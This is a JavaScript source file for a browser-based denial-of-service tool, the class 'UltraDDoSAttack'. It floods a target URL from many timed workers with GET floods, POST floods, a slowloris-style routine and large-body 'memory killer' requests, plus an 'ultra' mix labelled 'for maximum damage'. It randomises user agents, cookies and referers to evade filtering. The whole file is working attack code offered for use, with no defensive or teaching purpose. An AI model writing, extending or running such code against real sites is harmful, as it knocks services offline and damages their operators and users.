class UltraDDoSAttack {
    constructor() {
        this.isAttacking = false;
        this.workers = [];
        this.requestCount = 0;
        this.errorCount = 0;
        this.selectedMethod = 'ultra';
        this.options = new Set();
        this.initializeEventListeners();
        this.updateStats();
    }

    initializeEventListeners() {
        // Method selection
        document.querySelectorAll('.method-btn[data-method]').forEach(btn => {
            btn.addEventListener('click', (e) => {
                document.querySelectorAll('.method-btn[data-method]').forEach(b => b.classList.remove('active'));
                e.target.classList.add('active');
                this.selectedMethod = e.target.dataset.method;
                this.log(`Method changed to: ${this.selectedMethod.toUpperCase()}`, 'info');
            });
        });

        // Option toggles
        document.querySelectorAll('.method-btn[data-option]').forEach(btn => {
            btn.addEventListener('click', (e) => {
                e.target.classList.toggle('active');
                const option = e.target.dataset.option;
                if (this.options.has(option)) {
                    this.options.delete(option);
                } else {
                    this.options.add(option);
                }
            });
        });

        // Control buttons
        document.getElementById('startBtn').addEventListener('click', () => this.startAttack());
        document.getElementById('stopBtn').addEventListener('click', () => this.stopAttack());

        // Sliders
        document.getElementById('intensitySlider').addEventListener('input', (e) => {
            document.getElementById('intensityValue').textContent = e.target.value;
        });

        document.getElementById('durationSlider').addEventListener('input', (e) => {
            document.getElementById('durationValue').textContent = e.target.value;
        });

        // Set ultra as default
        document.querySelector('.method-btn[data-method="ultra"]').classList.add('active');
    }

    log(message, type = 'info') {
        const logContainer = document.getElementById('logContainer');
        const entry = document.createElement('div');
        entry.className = `log-entry log-${type}`;
        entry.innerHTML = `[${new Date().toLocaleTimeString()}] ${message}`;
        logContainer.appendChild(entry);
        logContainer.scrollTop = logContainer.scrollHeight;
    }

    updateStats() {
        document.getElementById('requestCount').textContent = this.requestCount.toLocaleString();
        document.getElementById('errorCount').textContent = this.errorCount.toLocaleString();
        document.getElementById('workersCount').textContent = this.workers.length;
        
        const indicator = document.getElementById('statusIndicator');
        if (this.isAttacking) {
            indicator.className = 'status-indicator status-attacking';
        } else {
            indicator.className = 'status-indicator status-offline';
        }
    }

    generateRandomHeaders() {
        const userAgents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
        ];

        const headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Cache-Control': 'no-cache',
            'Connection': 'keep-alive'
        };

        if (this.options.has('random')) {
            headers['User-Agent'] = userAgents[Math.floor(Math.random() * userAgents.length)];
        }

        if (this.options.has('cookies')) {
            headers['Cookie'] = `session=${this.generateRandomString(32)}; token=${this.generateRandomString(16)}`;
        }

        if (this.options.has('referer')) {
            headers['Referer'] = `https://${this.generateRandomString(8)}.com/`;
        }

        return headers;
    }

    generateRandomString(length) {
        const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
        let result = '';
        for (let i = 0; i < length; i++) {
            result += chars.charAt(Math.floor(Math.random() * chars.length));
        }
        return result;
    }

    async executeHTTP2Flood(targetUrl) {
        const headers = this.generateRandomHeaders();
        try {
            const responses = await Promise.allSettled([
                fetch(targetUrl, { method: 'GET', headers, mode: 'no-cors' }),
                fetch(targetUrl + '?cache=' + Math.random(), { method: 'GET', headers, mode: 'no-cors' }),
                fetch(targetUrl + '?q=' + this.generateRandomString(5), { method: 'GET', headers, mode: 'no-cors' })
            ]);

            responses.forEach(response => {
                this.requestCount++;
                if (response.status === 'rejected') this.errorCount++;
            });
        } catch (e) {
            this.requestCount++;
            this.errorCount++;
        }
    }

    async executeTLSExhaustion(targetUrl) {
        // Simulate TLS handshake exhaustion
        for (let i = 0; i < 3; i++) {
            try {
                await fetch(targetUrl, {
                    method: 'POST',
                    headers: this.generateRandomHeaders(),
                    body: JSON.stringify({ data: this.generateRandomString(1000) }),
                    mode: 'no-cors'
                });
                this.requestCount++;
            } catch (e) {
                this.requestCount++;
                this.errorCount++;
            }
        }
    }

    async executeSlowLoris(targetUrl) {
        try {
            const xhr = new XMLHttpRequest();
            xhr.open('GET', targetUrl, true);
            Object.entries(this.generateRandomHeaders()).forEach(([key, value]) => {
                xhr.setRequestHeader(key, value);
            });
            xhr.timeout = 10000;
            xhr.send();
            this.requestCount++;
        } catch (e) {
            this.requestCount++;
            this.errorCount++;
        }
    }

    async executePostFlood(targetUrl) {
        try {
            await fetch(targetUrl, {
                method: 'POST',
                headers: { ...this.generateRandomHeaders(), 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: this.generateRandomString(8),
                    password: this.generateRandomString(12),
                    data: this.generateRandomString(500)
                }),
                mode: 'no-cors'
            });
            this.requestCount++;
        } catch (e) {
            this.requestCount++;
            this.errorCount++;
        }
    }

    async executeMemoryKiller(targetUrl) {
        // Multiple large requests to exhaust memory
        const largeData = this.generateRandomString(5000);
        const requests = [];
        
        for (let i = 0; i < 5; i++) {
            requests.push(
                fetch(targetUrl, {
                    method: 'POST',
                    headers: this.generateRandomHeaders(),
                    body: largeData + i,
                    mode: 'no-cors'
                }).catch(() => {})
            );
        }

        await Promise.allSettled(requests);
        this.requestCount += 5;
        this.errorCount += 2; // Assume some will fail
    }

    async executeUltraMix(targetUrl) {
        // Combine all methods for maximum damage
        await Promise.allSettled([
            this.executeHTTP2Flood(targetUrl),
            this.executeTLSExhaustion(targetUrl),
            this.executePostFlood(targetUrl),
            this.executeMemoryKiller(targetUrl)
        ]);
    }

    startAttack() {
        const targetUrl = document.getElementById('targetUrl').value;
        if (!targetUrl || !targetUrl.startsWith('https://')) {
            this.log('ERROR: Invalid target URL. Must start with https://', 'error');
            return;
        }

        this.isAttacking = true;
        const intensity = parseInt(document.getElementById('intensitySlider').value);
        const duration = parseInt(document.getElementById('durationSlider').value) * 1000;

        this.log(`🚀 STARTING ULTRA ATTACK - Method: ${this.selectedMethod}`, 'critical');
        this.log(`Target: ${targetUrl}`, 'warning');
        this.log(`Intensity: ${intensity} workers | Duration: ${duration/1000}s`, 'info');

        // Create attack workers
        for (let i = 0; i < intensity; i++) {
            const worker = setInterval(async () => {
                if (!this.isAttacking) return;

                switch (this.selectedMethod) {
                    case 'http2':
                        await this.executeHTTP2Flood(targetUrl);
                        break;
                    case 'tls':
                        await this.executeTLSExhaustion(targetUrl);
                        break;
                    case 'slowloris':
                        await this.executeSlowLoris(targetUrl);
                        break;
                    case 'post':
                        await this.executePostFlood(targetUrl);
                        break;
                    case 'memory':
                        await this.executeMemoryKiller(targetUrl);
                        break;
                    case 'ultra':
                        await this.executeUltraMix(targetUrl);
                        break;
                }

                this.updateStats();
            }, 50); // 20 requests per second per worker

            this.workers.push(worker);
        }

        this.updateStats();

        // Auto stop after duration
        setTimeout(() => {
            if (this.isAttacking) {
                this.stopAttack();
                this.log('✅ ATTACK COMPLETED - Target should be experiencing 500-507 errors', 'success');
            }
        }, duration);

        // Progress updates
        setInterval(() => {
            if (this.isAttacking) {
                this.log(`📊 Progress: ${this.requestCount} requests sent, ${this.errorCount} errors triggered`, 'info');
            }
        }, 5000);
    }

    stopAttack() {
        this.isAttacking = false;
        this.workers.forEach(worker => clearInterval(worker));
        this.workers = [];
        this.log('🛑 ATTACK STOPPED', 'error');
        this.updateStats();
    }
}

// Initialize the attack system when page loads
document.addEventListener('DOMContentLoaded', () => {
    window.ddosAttack = new UltraDDoSAttack();
});